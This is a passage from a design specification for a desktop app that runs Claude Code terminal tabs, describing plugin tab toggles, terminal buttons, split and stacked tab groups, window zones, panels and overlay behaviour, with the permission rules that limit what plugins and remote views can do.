with Restart · Close, and runs only when the user clicks Restart. A saved command tab whose label
or command no longer validates is skipped. A running tool call does not survive. A window
*reopen* (§4 Window background) goes through the same path without a quit: the tabs are saved and
queued from the live ones as the window closes (`TabRestorer.requeue`), overlays are not restored.

**Plugin tab toggles.** A plugin's manifest may declare up to 2 `contributes.tabToggles` (`id`, a plain `title` of 1-40
characters, `kinds: ["claude"]`, optional `replies` and `icon`, one of `TAB_TOGGLE_ICONS`; `shared/tab-toggles.ts`). Every
Claude tab's menu then has a section per such plugin, its name as the caption and its toggles as checkboxes. The switch is
the person's alone, like the flag and the room mark: `TabManager.setPluginToggle` is its only writer on an open tab (a new
tab may start with the person's defaults, *Turn on in new tabs* below), reached only from the
shell page's `tabs.pluginToggle` (top frame, the owner's desktop page: the four channels `tabs.pluginToggle`,
`tabToggles.list`, `tabToggles.click` and `tabToggles.setDefault` are REMOTE_CLASS and GUEST_CLASS `no`, the `tabToggles.changed` catalogue event is
dropped for guests and never sent in server mode, and `guestTabInfo` strips `pluginToggles`); no host API, hook or `ccc` path
writes it (grep test). Main switches one on only while the plugin runs in the window and has not called it unavailable;
off always works. A switch is stored in the tab record as its key `<pluginId>/<toggleId>` with the `replies` bit the
manifest had when it was switched on (`pluginToggles`, `pluginToggleReplies`), kept across a restart while the plugin is
installed (restore drops the keys of plugins that are not; an uninstall drops them from open tabs, from the plans still
queued for restore and from every project record, open or not). Whenever the window's host is running, a switch whose
plugin it runs but no longer declares the toggle with that same bit (another `replies`, or the toggle gone) is dropped for
good, so an update that makes a toggle start reading replies turns it off, and a later update back cannot turn it on
again by itself; a plugin that is disabled or not running keeps its switches. The menu sends the `replies` bit it showed
and main refuses a switch-on when the live declaration differs (the plugin updated between the draw and the click).

*Turn on in new tabs.* Under each switch the menu has a second checkbox, "Turn on in new tabs": the person's own default,
kept by the cockpit app-wide in `app.json` › `tabToggleDefaults` (`{ key, replies }` entries, read leniently and capped at
`MAX_SAVED_TAB_TOGGLES`; `main/tabs/tab-toggle-defaults.ts`). Ticking it never changes the switch of the tab whose menu it
is in. Its one writer, `TabToggleDefaults.setTabToggleDefault`, is reached only from the shell page's
`tabToggles.setDefault` (REMOTE_CLASS and GUEST_CLASS `no`, refused in server mode, for a remote view and for anyone but the
owner, like `tabs.pluginToggle`); recording needs the toggle in the window's catalogue under the bit the menu showed (an
unavailable one may be ticked: the gate below checks it per tab), removing needs only the key, and an uninstall drops the
plugin's defaults. No host API, hook or `ccc` path names the writer, the channel or the create option (grep test). The
desktop page draws the tick from the catalogue's `defaults` (sent on `tabToggles.list` / `tabToggles.changed`, to every
project window after a change), ticked only while the toggle declares the stored bit. Like a stored switch, a default
whose plugin a running host (any window's) declares otherwise (another `replies`, or the toggle gone) is dropped for good
(`dropUndeclared`, beside `setDeclaredToggles`), so an update back cannot turn it on in new tabs again by itself; a plugin
that is disabled or not running keeps its defaults.
A default applies only to a Claude tab the person opens from the desktop page through `tabs.create` (the + button, the
new-tab menu, a shortcut, split beside): the router passes `from: 'desktop'` for a call from a view that is not remote and
is the owner's, never from the payload, and main (`createTab`, outside server mode) picks the defaults that pass the
click's own gate (`switchOnCheck`: the plugin live in this window, the toggle not unavailable, the running manifest's
`replies` equal to the stored bit) and hands them to `TabManager.create` (`defaultToggles`), so the tab is born with them as
a restored tab is. One that fails the gate is skipped for that tab, silently; the page never names the keys. Every other
Claude tab starts with all off: a plugin's (`ctx.sessions.open`, rooms, Autopilot), Discuss's New session, Ask's Continue in
a tab, a guest's, a browser view's, the first tab a window opens with, any in server mode; a restore and a restart keep
their saved switches. A default is the person's standing consent to that plugin reading the replies of the tabs they open,
which is why nothing but the person's own open applies it.

While a switch is on the tab shows the toggle's marker (a shell glyph picked by name, never plugin art); the plugin's
`ctx.tabToggles.setBusy` makes it pulse (only where the switch is on), `setUnavailable(reason)` greys the menu item with a
plain reason of at most 120 characters, and a click on the marker reaches `onMarkerClick` without selecting anything.
Busy and unavailable live in the window's `HostApi` and end with the plugin's copy (disable, host stop).

Replies: on a Stop main did not block (a room's Stop block delivers nothing; the turn's real end does) and after a block
that is undone because `ccc` closed unacked, the hook path hands the payload's `last_assistant_message` (Claude Code
2.1.332 declares it as an optional string) to the reply sink (`main/sessions/reply-sink.ts`), which posts
`sessions.reply` to the window's host once per switch on in that tab whose stored and declared `replies` are both true.
The text is cut to 64 KiB of UTF-8 on a character boundary (`truncated`); an empty or missing message, or a hook payload
over the CLI's 1 MiB cap (sent as `null`), delivers nothing. The sink never throws into the hook. The host's sessions hub
hands each event only to the named plugin, and splits the sessions list's `togglesByPlugin` so each plugin's
`SessionInfo.toggles` holds its own ids alone. Plugins share a host process, so that is the API's promise, not a boundary.
Not in server mode: the sink is not wired and `ctx.serverMode` tells the plugin (its speakers would be the server's).

**Plugin terminal buttons.** A plugin's manifest may declare any number of `contributes.terminalButtons` (no cap: the plugin decides, the person uninstalls one that crowds the view) (needs `main`): `id`
(`^[a-z][a-z0-9-]{0,31}$`, unique in the plugin), a plain `title` (1-40 characters, no control, bidi or invisible
characters; the tooltip and the accessible name), `icon` (one of core's drawings, `annotate`, `chat` or `dot`; a plugin
names one and never ships a file, so no plugin content reaches the shell page, as with a toggle's marker), `kinds`
(`["claude"]`, the only kind) and optional `position`, the plugin's choice of corner per button: `bottom-right` (the
default) or `top-right`. Built for Annotate (`cockpit.annotate`, the bundled plugin that opens Claude's last reply
for notes).

- **Drawn by core** (`TerminalView`, beside "Fit to this screen"), in each terminal pane of a Claude tab, split panes
  each on their own: a row of small icon buttons (30x30 px) in the pane's bottom-right corner, 16 px from the right
  edge and 4 terminal rows plus 12 px above the bottom, so above Claude Code's prompt box and footer, never over them.
  Buttons sit right to left in the catalogue's order (by plugin name, then manifest order) and wrap upward when the
  row is wider than the pane. `top-right` buttons form a second row at the pane's top, 10 px down (36 px while "Typed last
  on <device>" shows, so below that note), wrapping downward. "Fit to this screen" keeps its own corner at the bottom, below the row, so the two never meet. Hidden until the pointer is over that pane's terminal (a short
  fade, about 120 ms), hidden again when it leaves, and not shown while a mouse button is held (a selection drag).
  A mousedown on a button is default-prevented, so the terminal keeps the keyboard, and the click never reaches xterm.
- **Who sees them:** the owner's desktop window only, like tab toggles: never a browser view, a guest or server mode's
  hidden page, and no catalogue at all in server mode. A plugin that should work there too offers the same action as a
  command (Annotate does: "Annotate last reply" on the selected Claude tab).
- **Catalogue:** main builds it per window from the plugins running in that window's host whose manifests declare
  buttons (`terminalButtons.list`, pushed again as `terminalButtons.changed` when the host's plugin set changes):
  `{ key: '<pluginId>/<buttonId>', pluginName, title, icon }`. A key is drawn only while it is in the catalogue.
- **Click:** the shell page sends `terminalButtons.click { tabId, key }`. Main accepts it only from the owner's
  desktop page outside server mode, for a key in the window's live catalogue and a Claude tab of that window, and posts
  the host's `terminalButtons.click { pluginId, tabId, buttonId }` with the origin view `desktop`; anything else is
  refused (a stale click while the plugin went does nothing). REMOTE_CLASS `no`, GUEST_CLASS `no`, the event
  GUEST_EVENT `drop`. Only the shell page reaches it: no host-api, hook or socket path (grep test), so a plugin cannot
  fake the person's click for itself or another plugin.
- **Plugin side:** `ctx.terminalButtons.onClick(listener)`, `listener({ tabId, buttonId })`, returns a disposer; the
  hub hands each click only to the named plugin. Nothing is stored: a button has no state, so there is nothing to
  restore, sweep on uninstall or keep per tab. An older app has none: `typeof ctx.terminalButtons === 'object'`.

**Split groups.** Tabs (Claude, Shell, command tabs and page tabs, §4 "Page tabs"; never an overlay entry) can be shown
side by side as a *group*: a tree of panes (`shared/tab-groups.ts`: N-ary, same-direction splits
flattened, sizes as shares with a 10% minimum, a group always ≥ 2 panes; caps 8 panes, depth 4, 32
groups per project). Every pane is still its own tab with its dot, status, flag and session rules; a
plain tab has no group, and a project without groups behaves as before. A group is one of two kinds
(`TabGroup.kind`; design and decisions in `design-tab-groups.md`): a *split* (no `kind`, the panes side by side,
everything below) or a *tab group* (`kind: 'stack'`, one member shown at a time).
- *Tab groups (stacks).* Its root is one row of members with equal shares: a tab, or a *split member* (a pane subtree
  drawn with the split rules when shown, canonicalised as a split from its own root; `membersOf`, `memberOf`;
  design-tab-groups.md §12). Cap `GROUP_CAPS.maxStack` 16 tabs (each pane counts one), 8 panes per split member, each
  kind normalized with its own cap; both kinds count toward the 32. An absent or unknown
  `kind` reads as a split, so records saved before need no migration, and an older app reads a stack as a split clamped
  at 8. A tab is in one group of either kind at most. `groups.stack` (`with`: a new tab group of the two where
  `tabId` stood; `into`: appended to that group; `group` instead of `tabId`: a whole split as one member) makes and
  joins them (`stackWith`, `stackJoin`, `stackSplit`); `groups.remove { member }` takes a split member out as its own
  split right after the block (`removeMember`), and Ungroup all keeps split members as splits. The person's split or
  placement naming a member as anchor keeps it in the group (a tab member becomes a split member in place; a pane of a
  split member places inside it), and a plugin's is refused (`in-stack`). `resize` refuses a stack's own row only. Which member a view shows is per view and is its
  selected tab, like a split's focused pane. When the shown member leaves its stack the view shows
  `stackSuccessor` (next member, else previous, else the tab a dissolve left; a split member is named by its first open
  pane, and a pane leaving a split member that stays follows the split rule inside it), decided by the snapshot's shape alone,
  in the page (`selectionAfterSnapshot`) and in main (`successorsOf` in `TabGroups`, handed to `groupsChanged`) alike:
  the stack still there, or the tab gone (closed, or moved to the Terminal panel), gives the successor; the stack gone
  with the tab still open in the main area keeps the tab. A member closed or docked meanwhile is walked past, and so is
  one the view may not see (a guest's).
  The view's own close, Ungroup or move to the Terminal panel shows it with the keys; anything done elsewhere shows it
  keys off. A member's exit typed in the view (the exception under *Focus*) hands the keys to that successor alone
  (`departedPanes`), never to the view's most recently used member.
- *Every kind is a pane.* `isPaneKind` (`shared/tab-groups.ts`: `claude`, `shell`, `command`, `page`) is the one rule.
  `not-a-pane` stays in `TabGroups` for the next kind that is not one, and a loaded group naming such a tab loses
  that leaf. A page pane draws a header and an empty body; its frame lives in the fixed layer outside the React
  root and is placed over the body (`frameBoxes`, pixels from one measure), so a move, resize or ungroup changes a
  box and never reloads it. `joinOrder` lists the selected tab and the group's terminal members only: a page has no
  mirror to join. HostApi's `beside` check accepts any tab of the window as the anchor. Design and reasons:
  `design-split-pages.md`.
- *State.* Main is the one writer (`main/tabs/tab-groups.ts` `TabGroups`, beside `TabManager`).
  `TabManager` keeps the one tab order, and every group is contiguous in it, in pane reading order
  (`contiguousOrder`, rewritten through `TabManager.setOrder` after a group op), so the strip, tab
  shortcuts, the switcher and restore keep one order. The focused pane is the view's selected tab
  (`tabs.selected`, unchanged); zoom is per view and never saved; divider sizes are shared by every
  view (D1).
- *Channels.* Edits are small intents naming ids, never a whole tree: `groups.place` (drag to an edge,
  Split ▸ with another tab, move between groups), `groups.stack` (Group ▸), `groups.remove` (Ungroup), `groups.dissolve`, `groups.resize` (once, on
  drag release), `groups.rename`, `groups.get`; `tabs.create` with `beside` creates and places in one
  step (a refused placement leaves the tab plain); `tabs.reorder` with `block` moves a whole group,
  and a member's plain reorder is a no-op only at its own position or strictly between two of its
  group mates (in the order without it); anywhere else, just past its bracket included, it leaves the
  group there (D26 N2). Every id is looked up in the
  sender's project (unknown and foreign are one refusal, with no event); all are REMOTE_CLASS `yes`
  (a browser may rearrange, D12). Each change, and each change of the tab order, publishes one whole
  snapshot `groups.changed { seq, order, groups }` through `ViewRegistry` to every view (the sender
  too); `seq` is run-wide and pages drop an older one. A member closing (`TabLifecycle.closed`)
  loses its pane and may dissolve its group; an exited tab with its banner stays a pane.
- *Restore.* `ProjectRecord.tabGroups` is written in the same `registry.update` as `tabs`, through
  `TabRestorer` (so a quit's `frozen` keeps both), its leaves naming `TabRecord.id`s. Restored tabs
  get new ids: the restore maps each saved id to its new tab, and `TabGroups.restore` rebuilds the
  groups from the saved ones (`restoreGroups`: lenient, capped, every id re-minted; a leaf whose tab
  did not come back, such as a dropped plugin command tab or a failed spawn, is pruned) before the
  desktop's `tabs.list` reply. A window reopen (`requeue`) saves and queues the live groups the same
  way.
- *Browsers.* A browser reads the groups with `groups.get` after its tab list, like the desktop (the
  `ready` snapshot has no groups). A browser selecting a member follows every pane of its group
  (`ViewTerminals.selectGroup`, the list from main's groups): the selected one first, the others one
  at a time, each after the previous snapshot went out and the socket drained below 1 MiB; a group
  gaining a member joins it for every view showing that group. A reselect (every `groups.changed`
  re-runs it) replaces the queue but never forgets a join whose snapshot is still out (D23 R4). A tab group's tab member
  joins alone (`joinOrder` is `[tabId]`), a pane of a split member with that member's panes: a view streams only the
  member it shows. When that member leaves its stack
  elsewhere, main joins the successor for that view from its own record of the view's selection (`WebConnection`
  walks the candidates `groupsChanged` carries and takes the first that view may see), so stream and page agree with
  no message from the page. A view whose selected tab closes with no such successor (a plain tab, or the last tab of a
  group closed by Close all) joins the tab its page slides in: the nearest main-area tab to the right, else the left,
  among those it may see (`WebConnection.terminalClosed`); a split's pane is left to the page.
- *Plugins.* `ctx.sessions.open` / `openShell` / `openCommand` take `beside` (a tab of the host's own
  window, looked up in host-api before the open budget is spent; unknown and foreign are one error) and
  `side` (`right` or `down`); only the new tab is placed (`TabGroups.createBeside` with `plugin` and
  the host's plugin id), and it opens plain with `placed: false` when the anchor is gone, its group
  already has the plugin's `panesPerGroup` panes (a person's plugin limit, design-rooms.md §6: default
  4 = `GROUP_CAPS.pluginBelow`, 2 to `maxPanes` 8, read by main at each placement) or a pane it leaves
  would fall under 20x5 cells. A plugin's pane is placed evenly (`place` with `plugin`): beside an
  anchor whose parent split already runs the side's way (`down` in a column, `right` in a row) it joins
  that split after the anchor and every child gets an equal share, so a column of room members stays
  1/n each instead of 1/2, 1/4, 1/8. Any other anchor is halved, as before. The size check draws the
  group before and after in cells (`cellsOf`) and refuses when the new pane, or any pane the placement
  shrinks (nested splits inside a sibling too), falls under 20x5. It also refuses when some view of the
  project would start zooming the group to one pane (D5): each view reports its split area in pixels and
  its cell (`groups.area`, coalesced, kept per view and dropped when the view goes; server mode's hidden
  page does not count), and main runs the view's own rule (`autoZoomed`, `src/shared/pane-zoom.ts`, the
  code the page draws by) on the group before (the plain anchor for a plain tab) and after. A view zoomed
  before is zoomed either way and no reason. While no view has reported, main falls back to an
  approximation in its cells: the evened group (`evenRoot`) shown side by side before but not after, some
  pane under `AUTO_ZOOM_CELLS` (40x6) plus `PANE_CHROME_CELLS` (4x2); it can disagree with a view (tiny
  fonts, the 40-column boundary, dragged shares), which is why the geometry wins. A placement that hides
  every pane but one is no placement. The group's extent comes from the
  anchor's size read against the layout it was measured in, never the shares main has now: a view
  reports a pane's new size a round trip after a move, so TabGroups notes each tab's size and places at
  every layout change (`moved`), takes the place before the move for a size unchanged since, and the
  smallest extent of the places since for a newer one. A tab no view has sized yet has no size (its pty's
  spawn size, 80x24, is no pane's), and a size measured where the tab is now beats one that may come from
  an older place: when the anchor's is not such a size (a plugin opening panes back to back, each asked
  beside the last before any view reported it), the area comes from a group mate's such size, else from
  the older sizes of the anchor and its mates read as above (the smallest; refused when none can be told);
  only with no size in the group is nothing checked. Never from a tab outside the group: it may be hidden,
  and a hidden tab keeps its size after the window is resized. The person's own splits
  keep halving the pane they split: they act on that one pane and must not undo the sizes they dragged
  the siblings to, while a plugin cannot drag at all, so its stack would otherwise only shrink. The same three opens
  and `ctx.rooms.open` take `into` instead (never with `beside` or `side`; the anchor checked the same way, before the
  open budget): `TabGroups.createInto` with `plugin` appends the new tab to the anchor's tab group, or makes a tab group
  of a plain anchor and the new tab, and opens it plain (`placed: false`) when the anchor is gone, in a split, docked
  in the Terminal panel or its group full. A placed `into` is never shown or selected in any view, `focus: true`
  included (`pluginFocus` returns nothing for it); `beside` naming a stack member opens plain. No other plugin path
  reaches groups: host-api has no place, stack,
  remove, resize, reorder, dissolve or rename, and neither it nor the plugin host imports the groups
  or names a `groups.*` channel (`no-plugin-group-edits.test.ts`). `SessionInfo` has no group (D11),
  and there is no `ccc` command.
- *Focus (D3, D18, D22, D23, D24).* Nothing done elsewhere moves a view's keys: no group op, close,
  snapshot or restore sends `tabs.select`, and only the person's own act (a click on a pane or in
  the strip, a pane chord, their own close, Move out or Ungroup) chooses a focused pane. After a
  change elsewhere a view never follows its tab into an arrangement made elsewhere, and its keys go
  off (no pane marked focused, no terminal with the keys, no `tabs.selected` until the person acts;
  `keysOff` in `renderer/state/groups-state.ts`): a focused tab closed shows the pane that took its
  space; one now plain (moved out, its group ungrouped or dissolved) stays shown; one moved into
  another group shows what is left of its old group (or that group's remaining plain tab). The
  person's own close or move out moves the focus to the pane that took the space, keys on. The one
  exception to "an exit is elsewhere": a pane whose process exits and closes it (`tabExit`) while it
  was a view's selection and that view sent it the person's own keys (isPersonInput, the `typed`
  signal through `ViewSelections.typed`) within `EXIT_FOCUS_TYPED_MS` (1.5 s) was ended by the person
  there (Ctrl+D, `exit`): main (`TabManagerOptions.exitClosed`, `TabGroups.departedPanes`,
  `ViewSelections.exitFocus`, from its own record of who typed where and when, never a page's hint)
  sends that view alone `tabs.exitFocus` naming its most recently selected or typed-into remaining
  pane of the group (else the group's first, or the tab a dissolve left plain), and the page takes
  it, keys on, only while that close left it keys off. Every other view, an exit typed into longer
  ago or in another view, and every close that is not an exit stay keys off. Their own
  placement or Ungroup, or moving the other of two panes out, keeps it on the same terminal, keys on
  (the page knows the edits it sent). A plain tab closed elsewhere keeps the strip's rule. While the
  keys are off, commands on the active tab (`tab.close`, the flag, `pane.*` split, show beside, move
  out, zoom, resize, move) do nothing, and a `tabs.select` from main naming a pane the view shows is
  ignored (main's view of the selection is stale then). A pane hidden by zoom never takes the keys
  or the size.
- *Strip.* A group or split is one strip tab (`stripRuns` gives one entry per group; `renderer/tabs/strip-groups.ts`
  `stripTabWords`) standing for its current member (the shown one of a tab group, the focused pane of a split): its
  `data-tab-id`, its marks (a split's tab has no status dot), its kind mark (❐, ◫), its label (`groupLabel`: the name,
  else a stack's first member's title or a split's titles joined) and a ▾ n member list (`member-list.ts`) with every
  member's own marks, a ✕ per member, Ungroup and the group items (Rename, Equalize for a split, Ungroup all, Close
  all). The ▾ carries a `!` while a member this view does not show needs permission (a stack's hidden members, a
  split's members while it is not the active strip tab, a zoomed split's hidden panes; waiting does not count), named in
  words in its description. The group's name (`checkSessionName`: no control or bidi characters) is shown only as
  text, capped in width, never in place of a member's label, dot or tint. Closing a group's tab asks once, always,
  listing every member (`close-confirm.ts`). Cmd+N count strip entries; the tab switcher lists every member with a
  hint. The tab menu's Split ▸ (a new tab, or another tab outside a stack, right of or below this one) and Group ▸ (a
  plain tab) or Ungroup (a member) are `tab-menu.ts`'s.
- *A plugin's pane is never focused (D4).* A tab a plugin placed beside another is never sent a
  `tabs.select`, so a plugin cannot move the person's keystrokes into a pane they did not pick (a
  Claude tab waiting for input, a command it chose). With `focus: true`, main selects the anchor
  instead, in the origin view (else the desktop page), and does nothing when that view shows the
  anchor's group already; the new pane is visible beside it and takes focus only from the person. A
  plain open (no `beside`, or `placed: false`) keeps the usual rule: `focus: true` selects the new tab.

## 4. Window layout, zones, overlay

```
┌─● ● ●─ project ~/path │ slot sessions-strip (other windows)   [+] ──── slot usage-meter ⚙ ─┐
├──┬────────────┬─────────────────────────────────────────────┬────────────┬──┤
│ic│ panel A  … │ tabs: ( claude ● | claude ○ | >_ zsh ) [+]  │ panel X  … │ic│
│on│────────────│                                             │            │on│
│s │ panel B    │            terminal (xterm.js)              │            │s │
│  │            │                                             │            │  │
├──┴────────────┴─────────────────────────────────────────────┴────────────┴──┤
│ icons │ panel C  │ panel D  │                bottom zone                    │
└────────────────────────────────────────────────────────────────────────────┘
```

**Zones.** Left and right: an icon strip plus a panel area where open panels stack vertically
with draggable splitters. Bottom: the same, panels side by side. A click on an icon toggles its
panel; each zone collapses with a keybinding. Sizes, open panels and order are saved per project.
Plugins set a badge on their icon (a count or a "needs you" dot). The zone menu (move to
left / right / bottom, or hide, and Move up / down / to top within the zone) opens from the "…" button in a panel's header or a right-click on
its icon. The order of a zone's panels is the order of its `panels` list in the saved layout
(`placePanelAt`, `src/shared/layout.ts`: panel, zone and an index among the zone's other panels, the
panel taken out first and put back). An icon dragged in a strip (pointer events, `IconStrip.tsx`, with the
tab drag's threshold) calls it for the strip under the pointer, so one gesture reorders and moves across
zones. Main stays the authority: it normalizes and reconciles every layout the renderer sends, so
only existing panels in some order are stored (a forged list cannot add, duplicate or drop one). Hidden panels are listed under a "···" at the end of each strip. A collapsed bottom zone
keeps its strip, captioned "Bottom zone collapsed" with its key.

**Panel column and slots.** A plugin panel's frame sits in a column with the slot frames its plugin placed (`ctx.panels.slots`, §5 Slots): the `top` ones above, the `bottom` ones below, each at its placement height (24 to 600 px, within the provider's `minHeight` / `maxHeight`; a page may ask for less with `ccPanel.slot.setHeight`), and together at most 40 % of the panel's height each side so a slot never pushes the panel off. A slot frame is the provider's page in a sandboxed iframe the shell draws (`SlotFrame`, the panel loader and CSP); the host panel gets no handle on it. A hidden panel or a collapsed zone unmounts the panel and so its frames (the provider hears `onClose`); a webview panel sits in the same column. The top bar draws the app slot `sessions-strip` between the project name and the "+", taking the bar's height and, once its page has a port, the width the page reports (`ccPanel.slot.setWidth`; before a report the most the bar allows), capped so a drag gap always remains (design-next §2 "App slots") (before that, or with no provider, or "None", the bar is the name, the "+" and the gear); core draws no strip of its own (`cockpit.sessions` provides it, §3). The app slot `usage-meter` (the plan's usage, §3 "Status line"; the bundled `cockpit.usage` provides it) is drawn the same way at the bar's end before the gear: the bar's height, the page's reported width, capped at min(320 px, 30 vw) (`.titlebar-end .slot-frame-top-bar`), no room until connected, nothing without a provider or with "None" (`@slot:usage-meter`).

**Auto-hide.** The terminal is the priority. When the window narrows so the centre would be under
the minimum terminal width (Settings › General › Side panels; `app.json` › `zoneAutoHide`,
default on, and `minTerminalWidth`, default 720 px, 400 to 2000), the right zone's panel area hides
first, then the left one's; widening brings them back in reverse (left, then right), each only when
the centre keeps the minimum plus a 48 px margin with it shown, so a window resting at the threshold
does not flap. Widths are the zones' saved sizes (capped at 70vw like the CSS). The decision is the
renderer's, a pure function (`renderer/zones/auto-hide.ts`) fed by a ResizeObserver on the zones' row
(`use-auto-hide.ts`). Auto-hidden is the window's own state, never written to the layout: the zone stays
expanded with its panels open in the record, it is drawn like a collapsed zone (strip only), and a
zone the person closed (collapsed, or no panel open) is never auto-hidden, so it never comes back on
its own. Hiding is checked only when something the person did not ask for narrowed the terminal: the
window shrank, the minimum went up or the setting on, or panels appeared (the first layout, a plugin's
declaration). Opening a zone or dragging one wider is the person's pick and hides nothing. A request
to see an auto-hidden zone shows it: an icon click (opening the panel if it was closed), the zone's
toggle key, a panel opened or moved into it, or a panel show (`ctx.panels.show`, `ccc panel show`;
main publishes the view with `reveal` even when the layout did not change). It then stays until the
window next shrinks.

**Window chrome.** One bar across the top (variant A of the window redesign): the project's
folder glyph, name and path, then the `sessions-strip` slot (above), the "+", the `usage-meter` slot, then the gear. On macOS the bar is the
window's title bar: project windows use `titleBarStyle: 'hiddenInset'` with the traffic lights
centred on the 40px bar (`main/windows/window-chrome.ts`), the bar reserves their room (collapsed
in full screen, where macOS hides the lights: main sends `window.state` on `enter-full-screen` /
`leave-full-screen`, and `window.info` carries the state for a window restored in full screen)
and is a drag region, every control in it `no-drag` (the `sessions-strip` frame too, sized to its content so the
rest still drags; a double-click there runs the system's title-bar action, which Chromium implements for drag regions
in `NativeWidgetMacNSWindow sendEvent:`); full-window layers (overlays, settings) start under
it. Other platforms keep the native title bar above the same bar. The BrowserWindow title stays
the project's name (Window menu, Mission Control); the picker keeps its native frame (as a modal
child of a project window it is a sheet on macOS) and is never transparent (Window background
below). The tabs sit
above the terminal as a segmented control followed by the [+] menu (Claude, Shell, then the
"App commands" / "Project commands" groups under captions). Panel headers carry the title and the
"…" zone-menu button; splitters are a hairline with a grip mark that turns accent on hover or
focus. The project path is shown in full: project windows are not told the home folder, so it is
not abbreviated to `~`.

**Panels** are sandboxed iframes (`sandbox="allow-scripts"`, no same-origin, strict CSP) loaded
from the plugin's files, talking to their plugin backend through a `MessagePort` that main hands
over. The core injects the theme's CSS variables into every panel. The SDK also adopts constructable
stylesheets (no CSP change): first the component stylesheet `src/sdk/components.css` (`?raw` import,
every rule in `@layer cc` so a plugin's own rule wins; the shell's `styles.css` imports the same file; `ccc guide style`),
then edges-only scrolling (`src/sdk/scroll-edges-core.ts`, layer `cc.scroll`, `:where()` selectors): an edge-fade sheet
on every platform and a bar sheet (thin, transparent at rest) that waits for the theme message, which carries `mac`. On macOS
the bar sheet is on only while the page's own bars are classic (a mouse connected and "Show scroll bars" on Automatic, or
Always): `watchClassicBars` measures a probe in a shadow root that no sheet reaches (the bar sheet would turn overlay bars
classic and latch itself on) and re-measures on focus, resize, visibility and a pointer move at most every 2 s (plugging a
mouse in flips Chromium's bars); overlay bars already hide at rest, so the sheet is disabled in place for them. A page script
(`scroll-edges.ts`) marks scroll containers
(`data-cc-scroller`, from computed overflow, re-read per batch of DOM changes), the element scrolling
(`data-cc-scrolling`, 1 s) and the one whose bar the pointer is within 24px of (`data-cc-scroll-near`). The fade is a
`mask-image` gradient that takes the content from opaque 24px in to transparent at a hidden edge (a shadow painted under
opaque cards and was lost); its stops are two registered numbers driven by scroll-driven animations, so nothing runs on
the scroll path, and `if()` keeps the mask `none` while neither edge is hidden (a mask is a stacking context and clips
fixed descendants to the box; textareas and selects never get it, nor scrollers that are menus or dialogs, and a
scroller holding an open menu, `role="menu"` or non-modal dialog drops it through `:has()` while that is open). Browsers without scroll timelines or `if()` get the
same from attributes the script sets. The document scroller gets a fixed `:root::after` veil instead, a gradient of the
page's own background (`--cc-edge-canvas`, read by the script; else `--cc-bg`), since a mask on the root scrolls with the
document. The shell adopts the same sheets and runs the same script (`startShellScrolling`).

**Overlay stack.** Opened by plugins (API), the CLI and the user's overlay entries of the new-tab
menu (§3 Custom commands); covers the whole window (on macOS, everything under the in-page title bar); overlays stack.

- `terminal`: an argv command with a cwd in its own PTY; the overlay closes on exit and the
  opener gets the exit code. Its xterm fills the window under the overlay's title bar, with the
  terminal font of the tabs, and the PTY is resized with it (a TUI gets the real size).
- `html`: a plugin page in a sandboxed iframe with the panel message API. Opened with
  `ctx.overlay.start(spec)` it is two-way (below).
- `url`: an Electron `WebContentsView`, no Node, its own session partition; links to other
  sites open in the system browser.

Esc pops the top overlay, except in a terminal overlay of any opener (Esc belongs to the program,
nvim / lazygit / yazi need it; close with ✕ or Cmd+Shift+W, or by quitting the program). Neither
the shell page nor main's key watch takes Esc while a terminal overlay is on top. The opener receives a result when its overlay closes: exit code, a value
the page sent, or "dismissed". Esc on an html or url overlay (like ✕ and Cmd+Shift+W) resolves
`{ kind: 'dismissed' }` without asking the page, so a page that holds a draft posts it as it goes.

**Overlay size.** Every kind takes `size?: 'default' | 'large' | 'full'` (`OVERLAY_SIZES`,
`src/shared/ipc.ts`; anything else is refused by `parseOverlaySpec`). The overlay is a centered dialog:
`default` is 75 % of the window in both directions, `large` about 90 %, `full` the whole window below the
top bar with a small margin (`data-size` on `.overlay`, `styles.css`). The title bar and ✕ stay; a
terminal overlay's PTY is resized to the frame (the existing fit path). The CLI's `ccc overlay` and the
user's overlay entries use `default`.

**Two-way html overlays.** `ctx.overlay.start(spec)` returns `{ result, post, onMessage, close }`
(`open(spec)` is `start(spec).result`). The opener passes an `OverlayChannel` to `OverlayManager.start`,
kept on the overlay's record, so what the page posts without a `result` key reaches only that callback:
nothing a renderer sends can name another receiver, and a message for an overlay id of another window is
dropped (`pageMessage` looks the id up in the sender's own window stack). A page's `ccPanel.post(m)` with
a `result` key still closes the overlay; without one it is relayed (renderer → main → host RPC) to
`onMessage` and the overlay stays open. The host's `post` goes out as `overlays.message` once the renderer
reports the page's port up (`pageReady`); until then, and again after a renderer reload, it waits in a
per-overlay outbox (at most 100 messages and 8 MiB of JSON; a full outbox throws to the poster, with the
limit named). A message is at most `MAX_OVERLAY_MESSAGE_LENGTH` = 1 MiB less 8 KiB of JSON text, a page's
over-limit message is dropped with a log line, and a post to a gone overlay is a no-op. The constant lives
in `src/shared/overlay-message.ts`, not next to the panel SDK's cap: the transport is the host RPC, capped
at 1 MiB with its envelope, and a module shared with `panel.js` would pull a common chunk that `panel.js`
loads with `require`, which throws in a page. `post`/`onMessage` throw for a terminal or url overlay.
Ownership: only the plugin whose host opened the overlay can post to it or hear it (HostApi looks the
overlay up by its own plugin and handle).

**Overlay toolbar** (`OverlayToolbar.tsx`, design-next §3). One header row on every overlay kind, left to right:
the title (as wide as its text, ellipsis, full text in the tooltip; bold, or small and subtle with the spec's
`titleStyle: 'source'`, for a title that names the source, "✉ Gmail", while the page names the item; an older app
drops the key), the `start` buttons, a spacer, Discuss with
Claude, the buttons with no slot (labelled), "…" when buttons folded, a divider, the `icon` buttons (icon only, the
label as tooltip and accessible name; one whose icon fails to draw shows its label), and ✕ on the side the tab
close side setting names (first, before the title, when it is the left). The buttons are the opener's (`buttons` in
the spec, at most 4, clicks reach `handle.onButton`, `setButtons` replaces them) and the type buttons other plugins
add for the overlay's `type` (`ctx.overlay.buttons`); each says its place with `slot: 'start' | 'icon'` (absent: the
labelled group; `icon` needs an icon; an older app drops the key and shows labels). In `start` and the labelled
group the opener's come first, in `icon` last, so the opener's own icons end the row by ✕ (the mail window: Discuss ▾,
Ask, Done (Inbox), a divider, ✓ ↗ ⋯, ✕). There is no divider between the opener's and the type buttons. The row is 45 px
with 28 px controls (the mail window's mock-up). A button with `pressed` is a toggle (`aria-pressed`; pressed: the
accent's text on its soft fill, so the state is a colour of the text too, not only a faint fill), and adjoining `start`
toggles draw as one segmented control (`startRuns`: the issue / mail switch, whose halves may be the opener's and a
type button); a toggle alone, or folded into "…" (a checked item there), is a single button. More than 6
